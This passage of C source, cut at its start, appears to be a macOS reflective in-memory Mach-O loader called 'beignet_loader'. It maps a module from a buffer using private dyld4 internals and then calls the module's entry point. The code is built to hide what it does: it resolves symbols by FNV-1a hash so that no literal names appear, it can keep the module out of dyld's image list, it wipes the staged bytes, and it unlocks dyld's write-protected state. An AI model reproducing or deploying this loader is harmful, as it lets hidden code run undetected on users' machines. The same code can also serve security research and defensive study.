    (void)NSDestroyObjectFileImage_func(ofi);
    return 17;
  }

  // NSLookupSymbolInModule needs a literal name. The entry symbol's name is
  // not embedded in the loader image; recover it from the staged module's own
  // string table by scanning for the symbol whose FNV-1a hash matches.
  const char* entryName = 0;
  {
    struct mach_header_64* smh = (struct mach_header_64*)nsImage;
    struct load_command* slc = (struct load_command*)((char*)nsImage + sizeof(struct mach_header_64));
    struct symtab_command* ssymtab = 0;
    for (uint32_t i = 0; i < smh->ncmds; i++) {
      if (slc->cmd == LC_SYMTAB) {
        ssymtab = (struct symtab_command*)slc;
        break;
      }
      slc = (struct load_command*)((char*)slc + slc->cmdsize);
    }
    if (ssymtab) {
      // The copy is a flat file image, so symoff/stroff are direct file offsets.
      // Reject tables that would read outside the buffer.
      uint64_t symBytes = (uint64_t)ssymtab->nsyms * sizeof(struct nlist_64);
      if (ssymtab->symoff > (uint64_t)nsImageLen || symBytes > (uint64_t)nsImageLen - ssymtab->symoff ||
          ssymtab->stroff >= (uint64_t)nsImageLen) {
        (void)NSDestroyObjectFileImage_func(ofi);
        return 12;
      }
      char* sstrtab = (char*)((char*)nsImage + ssymtab->stroff);
      struct nlist_64* snl = (struct nlist_64*)((char*)nsImage + ssymtab->symoff);
      for (uint32_t i = 0; i < ssymtab->nsyms; i++) {
        if ((snl[i].n_type & N_EXT) && snl[i].n_value != 0) {
          uint64_t nameOff = (uint64_t)(uintptr_t)(sstrtab + snl[i].n_un.n_strx) - (uint64_t)(uintptr_t)nsImage;
          if (nameOff >= (uint64_t)nsImageLen) {
            continue;
          }
          if (fnv1a64_cstr(sstrtab + snl[i].n_un.n_strx) == entry_symbol_hash) {
            entryName = sstrtab + snl[i].n_un.n_strx;
            break;
          }
        }
      }
    }
  }
  if (!entryName) {
    (void)NSDestroyObjectFileImage_func(ofi);
    return 12;
  }
  void* sym = NSLookupSymbolInModule_func(module, entryName);
  if (!sym) {
    (void)NSDestroyObjectFileImage_func(ofi);
    return 12;
  }
  void* ns_addr_entry = NSAddressOfSymbol_func(sym);
  if (!ns_addr_entry) {
    (void)NSDestroyObjectFileImage_func(ofi);
    return 12;
  }

  if (!ns_addr_entry) {
    (void)NSDestroyObjectFileImage_func(ofi);
    return 12;
  }

  void (*ns_entry_func)(void) = (void (*)(void))ns_addr_entry;
  // The object file image keeps its own copy of the module bytes, so the
  // staging buffers are no longer needed once the entry point is resolved.
  if (depackedMapping) {
    (void)syscall_munmap(depackedMapping, depackedLen);
  } else {
    wipe_staged_buffer((uint64_t)buffer_ro, buffer_size);
  }
  ns_entry_func();
  (void)NSDestroyObjectFileImage_func(ofi);
  return 0;
#endif

  // Resolve the dyld4 internals we need from /usr/lib/dyld. Symbols are
  // looked up by FNV-1a hash so the loader image carries no literal names.
  JustInTimeLoaderMake2_ptr JustInTimeLoaderMake2_func = (JustInTimeLoaderMake2_ptr)find_symbol(dyld, 0xb581642b2e31c94aULL, slide);
  WithVMLayout_ptr WithVMLayout_func = (WithVMLayout_ptr)find_symbol(dyld, 0x85c80b3652c23262ULL, slide);
  AnalyzeSegmentsLayout_ptr AnalyzeSegmentsLayout_func = (AnalyzeSegmentsLayout_ptr)find_symbol(dyld, 0x5ff4a45fda878be7ULL, slide);
  WithRegions_ptr WithRegions_func = (WithRegions_ptr)find_symbol(dyld, 0x9738d47d1c6d177bULL, slide);
  // macOS 27 dyld uses UnsafeHeader directly, removing the withVMLayout step.
  // Select a complete ABI pair by symbol availability, not the OS version.
  JustInTimeLoaderMake3_ptr JustInTimeLoaderMake3_func = (JustInTimeLoaderMake3_ptr)find_symbol(dyld, 0xa3576529bcd0c4faULL, slide);
  WithRegionsSpan_ptr WithRegionsSpan_func = (WithRegionsSpan_ptr)find_symbol(dyld, 0x4266a1acba2b9633ULL, slide);
  bool useUnsafeHeader = JustInTimeLoaderMake3_func && WithRegionsSpan_func;
  LoadDependents_ptr LoadDependents_func = (LoadDependents_ptr)find_symbol(dyld, 0x4692a6b05112611dULL, slide);
  ApplyFixups_ptr ApplyFixups_func = (ApplyFixups_ptr)find_symbol(dyld, 0xc112cd4673681386ULL, slide);
  IncDlRefCount_ptr IncDlRefCount_func = (IncDlRefCount_ptr)find_symbol(dyld, 0xaa500839147a76cdULL, slide);
  RunInitializers_ptr RunInitializers_func = (RunInitializers_ptr)find_symbol(dyld, 0xeaac0795a32c6716ULL, slide);
  NotifyLoadSpan_ptr NotifyLoadSpan_func = (NotifyLoadSpan_ptr)find_symbol(dyld, 0xa582a21f09c5092bULL, slide);
  NotifyLoadArray_ptr NotifyLoadArray_func = (NotifyLoadArray_ptr)find_symbol(dyld, 0x0b5c769253948f46ULL, slide);

  DiagnosticsCtor_ptr DiagnosticsCtor_func = (DiagnosticsCtor_ptr)find_symbol(dyld, 0x91019624d9f14becULL, slide);
  DiagnosticsClearError_ptr DiagnosticsClearError_func = (DiagnosticsClearError_ptr)find_symbol(dyld, 0xbcc1227120c3c7ccULL, slide);
  DiagnosticsHasError_ptr DiagnosticsHasError_func = (DiagnosticsHasError_ptr)find_symbol(dyld, 0x89a034412c0f3a2bULL, slide);

  bool skipDyldRegistration = (flags & BEIGNET_FLAG_SKIP_DYLD_REGISTRATION) != 0;
  if (skipDyldRegistration) {
    // Modules with Objective-C content cannot skip registration: dyld notifies
    // libobjc while running their initializers, and libobjc requires the prior
    // map_images registration to resolve class data. Fall back to normal
    // registration when the module has an __objc_classlist section.
    // __objc_classlist lives in __DATA_CONST (or __DATA on older builds); check both.
    if (find_section((uint64_t)(uintptr_t)buffer, 0x080fa0ff7e0b71efULL /* "__DATA_CONST" */,
                     0x7eca289385a221b6ULL /* "__objc_classlist" */, 0) ||
        find_section((uint64_t)(uintptr_t)buffer, 0xfca67bfc8d71d4e3ULL /* "__DATA" */,
                     0x7eca289385a221b6ULL /* "__objc_classlist" */, 0)) {
      skipDyldRegistration = false;
    }
  }
  if ((!useUnsafeHeader && (!JustInTimeLoaderMake2_func || !WithVMLayout_func || !WithRegions_func)) ||
      !AnalyzeSegmentsLayout_func || !LoadDependents_func ||
      !ApplyFixups_func || !IncDlRefCount_func || !RunInitializers_func || !DiagnosticsCtor_func || !DiagnosticsClearError_func ||
      !DiagnosticsHasError_func || (!skipDyldRegistration && !NotifyLoadSpan_func && !NotifyLoadArray_func)) {
    return 4;
  }

#if !defined(__x86_64__)
  (void)useUnsafeHeader;
#endif

#if defined(__aarch64__)
  // Optional helpers for working with dyld's internal write-protected allocator/state.
  MemoryManager_ptr MemoryManager_func = (MemoryManager_ptr)find_symbol(dyld, 0x856f1a0cfeee62a0ULL, slide);
  LockGuard_ptr LockGuard_func = (LockGuard_ptr)find_symbol(dyld, 0x071139ccf715accc9ULL, slide);
  WriteProtect_ptr WriteProtect_func = (WriteProtect_ptr)find_symbol(dyld, 0x1a5ee0da1ddfe5c5ULL, slide);
  LockUnlock_ptr LockUnlock_func = (LockUnlock_ptr)find_symbol(dyld, 0xb840465f7ab772d7ULL, slide);
  WithProtectedStack_ptr WithProtectedStack_func =
      (WithProtectedStack_ptr)find_symbol(dyld, 0x03717b60fd346f6f8ULL, slide);

  void* mm = 0;
  void* protectedStack = 0;
  if (MemoryManager_func) {
    mm = MemoryManager_func();
    if (mm) {
      protectedStack = *(void**)((char*)mm + 0x30);
    }
  }
#elif defined(__x86_64__)
  // Under Rosetta/x86_64, direct lsl::MemoryManager manipulation is unstable
  // across dyld builds. Keep the amd64 path on dyld RuntimeState APIs only.
#endif

  // Allocate a region large enough for the mapped Mach-O.
  uintptr_t vmSpace = 0;
  bool hasZeroFill;
  AnalyzeSegmentsLayout_func((void*)buffer, &vmSpace, &hasZeroFill);
  (void)hasZeroFill;
  if (vmSpace == 0) {
    return 5;
  }

  void* loadAddressP = syscall_mmap(0, vmSpace, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANON | MAP_JIT, -1, 0);
  if (loadAddressP == (void*)-1 || loadAddressP == 0) {
    return 6;
  }
  uintptr_t loadAddress = (uintptr_t)loadAddressP;

  // Map segments into the reserved space.
  void (^mapRegions)(const struct Region*, size_t) = ^(const struct Region* regions, size_t count) {
    uint32_t segIndex = 0;
    for (size_t i = 0; i < count; i++) {
      const struct Region region = regions[i];
      if (region.isZeroFill || (region.fileSize == 0)) {
        continue;
      }
      if ((region.vmOffset == 0) && (segIndex > 0)) {
        continue;
      }
      int perms = (int)region.perms;
      if ((region.vmOffset >= vmSpace) || (region.fileSize > (vmSpace - region.vmOffset))) {
        continue;
      }
      void* segAddress = (void*)(loadAddress + region.vmOffset);
      // dyld rounds the last read-only __LINKEDIT region up to its VM size.
      // The source file can end earlier; mmap has already zero-filled the tail.
      uint64_t available = region.fileOffset < bufferLen ? bufferLen - region.fileOffset : 0;
      size_t copySize = region.fileSize < available ? region.fileSize : available;
      if (copySize != 0) {
        memcpy2(segAddress, (const void*)(buffer + region.fileOffset), copySize);
      }
      syscall_mprotect(segAddress, region.fileSize, perms);
      ++segIndex;
    }
  };
  if (useUnsafeHeader) {
    WithRegionsSpan_func((void*)buffer, ^(struct SpanOfRegions regions) {
      mapRegions(regions.elements, regions.count);
    });
  } else {
    WithRegions_func((void*)buffer, ^(struct ArrayOfRegions* regions) {
      mapRegions(regions->_elements, regions->_usedCount);
    });
  }

  // Scratch space for dyld4 structs (avoid __block). Keep this large enough to
  // host a real dyld Diagnostics object.
  void* structspaceP = syscall_mmap(0, 0x4000, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANON, -1, 0);
  if (structspaceP == (void*)-1 || structspaceP == 0) {
    return 7;
  }
  uintptr_t structspace = (uintptr_t)structspaceP;

  uint64_t* rtopLoader = (uint64_t*)structspace;
  uintptr_t cursor = structspace + sizeof(void*);

  struct FileID* fileid = (struct FileID*)cursor;
  cursor += sizeof(struct FileID);
  fileid->iNode = 0;
  fileid->modTime = 0;
  fileid->isValid = false;

  void* diag = (void*)cursor;
  cursor += 0x1000;
  DiagnosticsCtor_func(diag);

  struct LoadChain* loadChainMain = (struct LoadChain*)cursor;
  cursor += sizeof(struct LoadChain);

  struct LoadChain* loadChainCaller = (struct LoadChain*)cursor;
  cursor += sizeof(struct LoadChain);

  struct LoadChain* loadChain = (struct LoadChain*)cursor;
  cursor += sizeof(struct LoadChain);

  struct LoadOptions* depOptions = (struct LoadOptions*)cursor;
  cursor += sizeof(struct LoadOptions);
  int* rcSlot = (int*)cursor;
  cursor += 8;
  *rcSlot = 0;
  struct ArrayOfLoaderPointers* pendingLoads = (struct ArrayOfLoaderPointers*)cursor;
  cursor += sizeof(*pendingLoads);

	  void (^doLoad)(void) = ^(){
	    struct Loaded* loaded = (struct Loaded*)((char*)apis + 32);
	    uintptr_t startLoaderCount = loaded->size;

	    DiagnosticsClearError_func(diag);
	    *rtopLoader = 0;
	    if (useUnsafeHeader) {
	      *rtopLoader = (uint64_t)JustInTimeLoaderMake3_func(apis, (void*)loadAddress, "a", fileid, 0, false, true, false, 0);
	    } else {
	      WithVMLayout_func((void*)loadAddress, diag, ^(const void* layout) {
	        *rtopLoader = (uint64_t)JustInTimeLoaderMake2_func(apis, (void*)loadAddress, "a", fileid, 0, false, true, false, 0, layout);
	      });
	    }
	    if (DiagnosticsHasError_func(diag)) {
	      *rcSlot = 8;
	      return;
	    }
	    void* topLoader = (void*)(uintptr_t)(*rtopLoader);
	    if (!topLoader) {
	      *rcSlot = 8;
	      return;
	    }
	    // Both constructors receive leaveMapped=true; no private field write is needed.

    loadChainMain->previous = 0;
    loadChainMain->image = *(void**)((char*)apis + 24);

    loadChainCaller->previous = loadChainMain;
    loadChainCaller->image = loaded->elements[0];

    loadChain->previous = loadChainCaller;
    loadChain->image = topLoader;

    depOptions->staticLinkage = false;
    depOptions->rtldLocal = false;
    depOptions->rtldNoDelete = true;
    depOptions->canBeDylib = true;
	    depOptions->rpathStack = loadChain;
	    depOptions->useFallBackPaths = true;

	    DiagnosticsClearError_func(diag);
	    LoadDependents_func(topLoader, diag, apis, depOptions);
	    if (DiagnosticsHasError_func(diag)) {
	      *rcSlot = 9;
	      return;
	    }

    uintptr_t newLoadersCount = loaded->size - startLoaderCount;
	    void** newLoaders = &loaded->elements[startLoaderCount];
	    if (newLoadersCount != 0) {
	      ApplyFixups_ptr ApplyFixups = ApplyFixups_func;
	      struct DyldCacheDataConstLazyScopedWriter dcdclsw = { apis, false };
	      for (uintptr_t i = 0; i != newLoadersCount; ++i) {
	        void* ldr = newLoaders[i];
	        ApplyFixups(ldr, diag, apis, &dcdclsw, true, 0);
	      }
	      if (DiagnosticsHasError_func(diag)) {
	        *rcSlot = 9;
	        return;
	      }
	    }

	    IncDlRefCount_func(apis, topLoader);
	    if (newLoadersCount != 0) {
	      // Image callbacks may load more libraries and reallocate state.loaded.
	      // Keep an independent snapshot in a mapping, not on the protected stack.
	      size_t bytes = newLoadersCount * sizeof(void*);
	      void* snapshot = syscall_mmap(0, bytes, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANON, -1, 0);
	      if (snapshot == (void*)-1 || snapshot == 0) {
	        *rcSlot = 7;
	        return;
	      }
	      pendingLoads->_elements = memcpy2(snapshot, newLoaders, bytes);
	      pendingLoads->_allocCount = newLoadersCount;
	      pendingLoads->_usedCount = newLoadersCount;
	    }
	    *rtopLoader = (uint64_t)topLoader;
	  };

#if defined(__aarch64__)
  void (^doLoadWithWritableDyldState)(void) = ^(){
    bool entered = enter_writable_dyld_state(mm, LockGuard_func, WriteProtect_func, LockUnlock_func);
    doLoad();
    if (entered) {
      exit_writable_dyld_state(mm, LockGuard_func, WriteProtect_func, LockUnlock_func);
    }
  };

  if (protectedStack && WithProtectedStack_func) {
    WithProtectedStack_func(protectedStack, ^{
      doLoadWithWritableDyldState();
    });
  } else {
    doLoadWithWritableDyldState();
  }
#elif defined(__x86_64__)
  doLoad();
#else
  doLoad();
#endif

  if (*rcSlot != 0) {
    (void)syscall_munmap(structspaceP, 0x4000);
    return *rcSlot;
  }

  void* topLoader = (void*)(uintptr_t)(*rtopLoader);
  if (!topLoader) {
    (void)syscall_munmap(structspaceP, 0x4000);
    return 8;
  }

  // Match dyld's lifecycle: register images (including Objective-C classes)
  // before running initializers. Both can re-enter dlopen, so call them after
  // leaving the protected stack and writable-state callback above.
  // With SkipDyldRegistration, the loaded module stays out of dyld's image
  // list, but its dependencies are still registered: their Objective-C content
  // must reach libobjc's map_images before any +load runs, otherwise
  // superclass lookups in load_images dereference unregistered classes.
  if (pendingLoads->_usedCount != 0) {
    if (skipDyldRegistration) {
      // The top loader is the module itself; keep only the dependencies.
      uintptr_t kept = 0;
      void** elements = pendingLoads->_elements;
      for (uintptr_t i = 0; i < pendingLoads->_usedCount; i++) {
        if (elements[i] != topLoader) {
          elements[kept++] = elements[i];
        }
      }
      pendingLoads->_usedCount = kept;
      pendingLoads->_allocCount = kept;
    }
  }
  if (pendingLoads->_usedCount != 0) {
    if (NotifyLoadSpan_func) {
      struct SpanOfLoaderPointers loaders = { pendingLoads->_elements, pendingLoads->_usedCount };
      NotifyLoadSpan_func(apis, &loaders);
    } else {
      NotifyLoadArray_func(apis, pendingLoads);
    }
    (void)syscall_munmap(pendingLoads->_elements, pendingLoads->_usedCount * sizeof(void*));
  }
  RunInitializers_func(topLoader, apis);

  // Resolve the entry symbol directly from the loaded image. This avoids
  // dyld-private handle conversion APIs that vary across versions/architectures.
  struct mach_header_64* loadedMh = (struct mach_header_64*)(uintptr_t)loadAddress;
  struct segment_command_64* loadedText = 0;
  struct load_command* llc = (struct load_command*)((char*)loadedMh + sizeof(*loadedMh));
  for (uint32_t i = 0; i < loadedMh->ncmds; i++) {
    if (llc->cmd == LC_SEGMENT_64) {
      struct segment_command_64* seg = (struct segment_command_64*)llc;
      if (fnv1a64_fixed16(seg->segname) == 0xd30aad1d86838784ULL /* "__TEXT" */) {
        loadedText = seg;
        break;
      }
    }
    llc = (struct load_command*)((char*)llc + llc->cmdsize);
  }
  if (!loadedText) {
    return 10;
  }
  if (loadAddress < loadedText->vmaddr) {
    return 11;
  }

  uint64_t imageSlide = loadAddress - loadedText->vmaddr;
  void* addr_entry = find_symbol((uint64_t)loadAddress, entry_symbol_hash, imageSlide);
  if (!addr_entry) {
    return 12;
  }

  // All segments have been copied into the mapped image and fixups applied,
  // so the staged module bytes and the scratch page are no longer needed.
  if (depackedMapping) {
    (void)syscall_munmap(depackedMapping, depackedLen);
  } else {
    wipe_staged_buffer((uint64_t)buffer_ro, buffer_size);
  }
  (void)syscall_munmap(structspaceP, 0x4000);

  void (*entry_func)(void) = (void (*)(void))addr_entry;
  entry_func();

  return 0;
}

int main(int argc, char** argv)
{
  (void)argc;
  (void)argv;
  (void)beignet_loader(0, 0, 0, 0);
  return 0;
}
